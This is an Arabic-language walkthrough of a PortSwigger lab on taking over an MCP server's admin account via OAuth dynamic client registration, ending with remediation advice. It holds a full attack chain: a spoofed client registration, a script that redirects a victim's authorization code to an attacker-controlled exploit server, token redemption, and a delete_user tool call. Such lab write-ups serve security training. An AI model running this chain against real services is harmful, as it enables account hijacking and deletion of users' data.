# [MCP OAuth account takeover via dynamic client registration](https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration)

## **`الهدف`**
احصل على الـ `access token` لحساب `administrator` واستخدمه لحذف حساب `Carlos` باستخدام سيرفر `MCP`.
## **`خطوات الحل`**
سنقوم بتسجيل الدخول إلى حساب `wiener:peter` ثم سنقوم بإرسال طلب عرض الأدوات إلى `/mcp`
```http
POST /mcp HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Content-Type: application/json
Accept: application/json, text/event-stream
Content-Length: 46

{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

وسنجد أن الاستجابة تعرض رسالة عدم امتلاك صلاحية بالإضافة إلى ترويسة `WWW-Authenticate` تشير إلي `/.well-known/oauth-protected-resource`
```http
HTTP/2 401 Unauthorized
Content-Type: application/json; charset=utf-8
Www-Authenticate: Bearer resource_metadata="https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/.well-known/oauth-protected-resource"
X-Frame-Options: SAMEORIGIN
Content-Length: 14

"Unauthorized"
```

بعد ذلك سنتوجه إلى مسار `.well-known/oauth-protected-resource`
```http
GET /.well-known/oauth-protected-resource HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Content-Type: application/json
Accept: application/json, text/event-stream
```

وسنجد الاستجابة كالتالي:
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Cache-Control: no-store
X-Frame-Options: SAMEORIGIN
Content-Length: 216

{"resource":"https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/mcp","authorization_servers":["https://0a1f004503bb99738000fd0900de002e.web-security-academy.net"],"bearer_methods_supported":["header"]}
```

لذلك سنتوجه إلى مسار `.well-known/oauth-authorization-server`
```http
GET /.well-known/oauth-authorization-server HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Content-Type: application/json
Accept: application/json, text/event-stream
```

وسنجد الاستجابة كالتالي:
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Cache-Control: no-store
X-Frame-Options: SAMEORIGIN
Content-Length: 567

{
  "issuer": "https://0a1f004503bb99738000fd0900de002e.web-security-academy.net",
  "authorization_endpoint": "https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/oauth/authorize",
  "token_endpoint": "https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/oauth/token",
  "registration_endpoint": "https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/oauth/register",
  "response_types_supported": [
    "code"
  ],
  "grant_types_supported": [
    "authorization_code"
  ],
  "code_challenge_methods_supported": [
    "S256"
  ],
  "token_endpoint_auth_methods_supported": [
    "none"
  ]
}
```

وسيتوضح لنا عدة مسارات مهمة سنحتاجها في بقية الحل بالإضافة إلى معلومة هامة وهي أن طريقة `S256 PKCE` هي فقط المدعومة.

بعد ذلك سنقوم بإرسال طلب لتسجيل عميل يقوم بإعادة توجيه إلى سيرفر الاستغلال، مع ملاحظة أنه يجب أن يكون اسم العميل `Shop Assistant` في هذا اللاب.
```http
POST /oauth/register HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Content-Type: application/json
Accept: application/json, text/event-stream
Content-Length: 133

{"client_name":"Shop Assistant","redirect_uris":["https://exploit-0a2700cd035a99ec80eefc1b01c5009d.exploit-server.net/callback"]}
```

وسنجد أن الاستجابة تدل على النجاح
```http
HTTP/2 201 Created
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 275

{"client_id":"CbEB3ki8rSmzJuSkKIKa17nbMClQUTyU","client_name":"Shop Assistant","redirect_uris":["https://exploit-0a2700cd035a99ec80eefc1b01c5009d.exploit-server.net/callback"],"token_endpoint_auth_method":"none","grant_types":["authorization_code"],"response_types":["code"]}
```

**`ملاحظة:`** سنحتاج إلى الاحتفاظ بقيمة الـ `client_id` لأننا سنستخدمه في بقية الحل.

والأن سنحتاج إلى القيام بإنشاء الـ `code challenge` والـ `verifier` وللتسهيل يمكن استعمال الأمثلة المرفقة في الحل الرسمي للـ `PortSwigger`:
```
Verifier : dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
Challenge: E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM
```

**`ملاحظة:`**  الـ `verifier` هي قيمة عشوائية يمكنك إختيارها ولكن يُفضل أن تكون داخل الطول المسموح به حسب [`RFC 7636`](https://www.rfc-editor.org/info/rfc7636/) وهو من `43 إلى 128` حرف، وبعد ذلك تُستعمل هذه القيمة في تحديد الـ `challenge` كالتالي:
```
challenge = Base64URL( SHA256( verifier ) )
```
حيث:
1. تأخد الـ `verifier` كنص.
2. تحوله لـ `Bytes` (عادة `ASCII/UTF-8`).
3. تقوم بعمل `SHA-256` عليه ، فينتج `32 Byte`.
4. تقوم بعمل `Base64URL` للـ `32 Byte`.
5. تحذف علامة `=` من نهايته `Padding`.

ويمُكن استعمال السكريبت التالي للقيام بذلك:

```Python
#!/usr/bin/env python3
"""
PKCE helper for OAuth 2.0 (RFC 7636).

Usage:
    python pkce.py <verifier>        Convert an existing verifier to its S256 challenge
    python pkce.py --generate [len]  Generate a new verifier (default length: 64)
    python pkce.py                   Same as --generate with default length

Examples:
    python pkce.py dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
    python pkce.py --generate
    python pkce.py --generate 128
"""

import base64
import hashlib
import secrets
import string
import sys

# RFC 7636: unreserved characters = ALPHA / DIGIT / "-" / "." / "_" / "~"
UNRESERVED = string.ascii_letters + string.digits + "-._~"


def generate_verifier(length: int = 64) -> str:
    """Generate a cryptographically random PKCE code verifier."""
    if not 43 <= length <= 128:
        raise ValueError("Verifier length must be between 43 and 128 characters (RFC 7636).")
    return "".join(secrets.choice(UNRESERVED) for _ in range(length))


def s256_challenge(verifier: str) -> str:
    """Return BASE64URL(SHA256(ASCII(verifier))) without padding."""
    digest = hashlib.sha256(verifier.encode("ascii")).digest()
    return base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")


def main() -> int:
    args = sys.argv[1:]

    if not args or args[0] in ("-g", "--generate"):
        length = 64
        if len(args) > 1:
            try:
                length = int(args[1])
            except ValueError:
                print("Error: length must be an integer.", file=sys.stderr)
                return 1
        try:
            verifier = generate_verifier(length)
        except ValueError as exc:
            print(f"Error: {exc}", file=sys.stderr)
            return 1
        print(f"Verifier : {verifier}")
        print(f"Challenge: {s256_challenge(verifier)}")
        return 0

    if args[0] in ("-h", "--help"):
        print(__doc__.strip())
        return 0

    verifier = args[0]

    # These are warnings, not hard errors, so the tool still works with test values.
    if not 43 <= len(verifier) <= 128:
        print(
            "Warning: RFC 7636 recommends a verifier length between 43 and 128 characters.",
            file=sys.stderr,
        )
    if any(ch not in UNRESERVED for ch in verifier):
        print(
            "Warning: the verifier contains characters outside the RFC 7636 unreserved set.",
            file=sys.stderr,
        )

    try:
        challenge = s256_challenge(verifier)
    except UnicodeEncodeError:
        print("Error: the verifier must contain ASCII characters only.", file=sys.stderr)
        return 1

    print(f"Verifier : {verifier}")
    print(f"Challenge: {challenge}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())

```


ولتشغيل السكريبت تحتاج إلى نسخ الكود إلى برنامج أو أداة نصوص مثل `Notepad` وحفظه بإمتداد `py` بأى إسم عشوائي، كمثال: `pkce` وتشغيله بإستخدام إحدي الأوامر التالية من داخل الـ `Terminal`
```shell
python pkce.py --generate 
أو
python3 pkce.py --generate 
```

وسينتج لك التالي:
```
Verifier : q21LdaziZmnfc08~2Jf4k2X98BZp3DL4x-uZPCTM.KFsgobt8OR8Tjc9yVfsPoZl
Challenge: Udm11L7HtC4AFJfrfYCwxfaYQLRee55DT1Ef-u4xTeg
```

وكذلك يُمكنك تحديد طول معين من `43 إلى 128` حرفبإستخدام إحدي الأوامر التالية من داخل الـ `Terminal`
```Shell
python pkce.py --generate 80
أو
python3 pkce.py --generate 80
```

وكذلك يُمكن إستخدامه إذا كنت تريد تحويل قيمة `verifier` معينة إلى `Challenge` بإستخدام إحدي الأوامر التالية من داخل الـ `Terminal`
```Shell
python pkce.py --generate TEST
أو
python3 pkce.py --generate TEST
```

والقيم التي استخدمتها في حل اللاب هي:
```
Verifier : BxBTF5GFECerj8IOt4oOdo2s4uxBRAnoju7Ass_tYmzRco8Ori
Challenge: bj8BRzst9HGBB4F42384PW3ZJTOlBOOfFAEnjFl7OeY
```

وبعد ذلك لذلك سنقوم بالدخول إلى السيرفر الاستغلال الخاص بنا الذي يوفره اللاب ونضع السكريبت التالي في خانة `Body`.

```html
<script>
location = 'https://0a1f004503bb99738000fd0900de002e.web-security-academy.net/oauth/authorize?response_type=code&client_id=CbEB3ki8rSmzJuSkKIKa17nbMClQUTyU&redirect_uri=https://exploit-0a2700cd035a99ec80eefc1b01c5009d.exploit-server.net/callback&state=1&code_challenge=bj8BRzst9HGBB4F42384PW3ZJTOlBOOfFAEnjFl7OeY&code_challenge_method=S256';
</script>
```
ونقوم بالضغط على `Store` ثم `Deliver exploit to victim` وبعد ذلك نتوجه إلى `Acces log` لنلاحظ وجود سطر يشبه التالي:

```
10.0.3.153      2026-12-03 05:08:36 +0000 "GET /callback?code=q3zRBJyuE5J3OUbJff93ezH8ebUf5QHf&state=1 HTTP/1.1" 404 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
```

وسنقوم بنسخ قيمة الـ `Code` ونعود إلى `Burp Suite` ونقوم بإرسال الطلب التالي، مع مراعاة أنه لا يجب أن ينتهى الطلب بـ `/r/n`
```http
POST /oauth/token HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 265

grant_type=authorization_code&code=q3zRBJyuE5J3OUbJff93ezH8ebUf5QHf&client_id=CbEB3ki8rSmzJuSkKIKa17nbMClQUTyU&redirect_uri=https://exploit-0a2700cd035a99ec80eefc1b01c5009d.exploit-server.net/callback&code_verifier=BxBTF5GFECerj8IOt4oOdo2s4uxBRAnoju7Ass_tYmzRco8Ori
```

وسنجد الاستجابة بها الـ `access token`
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Cache-Control: no-store
Set-Cookie: session=7Ej1emXAydEWFjdbnot61txBRc8IhNs3; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 91

{"access_token":"1mFf1uotoLYmtH2lqEtlmlhuwrls9HIl","token_type":"Bearer","expires_in":3600}
```

بعد ذلك سنقوم بإرسال طلب تهيئة إلى `/mcp` مع وضع الـ `access token` الذي حصلنا عليه من الخطوة السابقة في ترويسة `Authorization: Bearer`
```http
POST /mcp HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Authorization: Bearer 1mFf1uotoLYmtH2lqEtlmlhuwrls9HIl
Content-Type: application/json
Content-Length: 157

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

وسنجد أن الاستجابة تدل على النجاح
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 349

{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{"listChanged":false}},"serverInfo":{"name":"shop-mcp","version":"1.0.0"},"instructions":"Sign in with OAuth. Our Shop Assistant desktop app is registered as client_id shop-assistant, and any MCP client that supports dynamic client registration can connect."}}
```

بعد ذلك سنقوم بإستخدام أداة الحذف لحذف `Carlos`
```http
POST /mcp HTTP/2
Host: 0a1f004503bb99738000fd0900de002e.web-security-academy.net
Cookie: session=LymOI3bmZl9BlUwVYOfigewcWXTUiLlQ
Authorization: Bearer 1mFf1uotoLYmtH2lqEtlmlhuwrls9HIl
Content-Type: application/json
Content-Length: 114

{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

وسنجد أن الاستجابة تدل على النجاح لننتهي من حل اللاب.
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 103

{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"Deleted carlos"}],"isError":false}}
```
## **`ترقيع الثغرة`**
يجب أن يعتمد سيرفر التفويض `Authorization Server` بشكل أساسي على ربط موافقة المستخدم `User Consent` بالمعرف الفريد للعميل `client_id` الذي يولده السيرفر وعدم الاعتماد نهائياً على الاسم الظاهري للعميل `client_name` لتذكر الموافقات السابقة.

ويجب تطبيق تحقق صارم على عناوين إعادة التوجيه `redirect_uris`، بحيث يتم رفض العناوين الخارجية العشوائية والاقتصار على قائمة بيضاء `Allowlist` من النطاقات الموثوقة أو عناوين الاسترجاع المحلية `Loopback Addresses` فقط لعملاء `MCP` المحليين.

ويجب منع انتحال أسماء التطبيقات الرسمية عبر حجز أسماء العملاء المعتمدين مثل `Shop Assistant` ورفض أي طلب تسجيل ديناميكي يحاول استخدامها.

ويجب عدم السماح بتجاوز شاشة الموافقة تلقائياً `Silent Consent / Auto-Approve` عند التعامل مع الحسابات ذات الصلاحيات العالية مثل `administrator` أو عند طلب صلاحيات حساسة تتيح الوصول لأدوات خطيرة على سيرفر `MCP` مثل `delete_user`، بحيث يُطلب من المستخدم تأكيد صريح قبل إصدار رمز التفويض `Authorization Code`.

ويجب تفعيل التسجيل والمراقبة الأمنية `Security Logging & Monitoring` على نقطة النهاية `/oauth/register` ونقطة التفويض `authorization_endpoint` لرصد محاولات تسجيل عملاء بأسماء مكررة أو نطاقات إعادة توجيه غير معتادة، مع تطبيق حد لمعدل الطلبات `Rate Limiting` لمنع استغلال التسجيل الديناميكي.
